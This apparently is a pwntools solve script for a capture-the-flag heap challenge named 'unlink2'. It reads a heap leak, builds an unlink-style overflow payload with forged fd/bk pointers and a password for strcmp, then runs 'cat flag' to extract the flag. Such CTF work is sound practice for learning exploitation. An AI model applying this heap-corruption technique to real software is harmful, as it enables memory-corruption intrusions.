from pwn import *
import re

elf = ELF('./unlink2')
io = process('./unlink2')

# address of password
pass_addr = elf.symbols['pass']

# get heap leak from output
io.recvuntil(b"@ ")
leak = io.recvuntil(b" ?").strip().decode()
addr = int(leak.replace(" ?", "").strip(), 16)

# calculate pointers for unlink swap
target_ptr = addr + 0x50 + 0x1c
fd = target_ptr - 12
bk = addr + 50

# same payload as previous level
payload = b"A" * 32 # padding
payload += p32(32) # previous size
payload += p32(8) # bypass nextinuse
payload += p32(fd) # target
payload += p32(bk) # password address
payload = payload.ljust(50, b"B") # alignment
payload += b"25082\x00" # password for strcmp

io.sendline(payload)

sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag.decode())
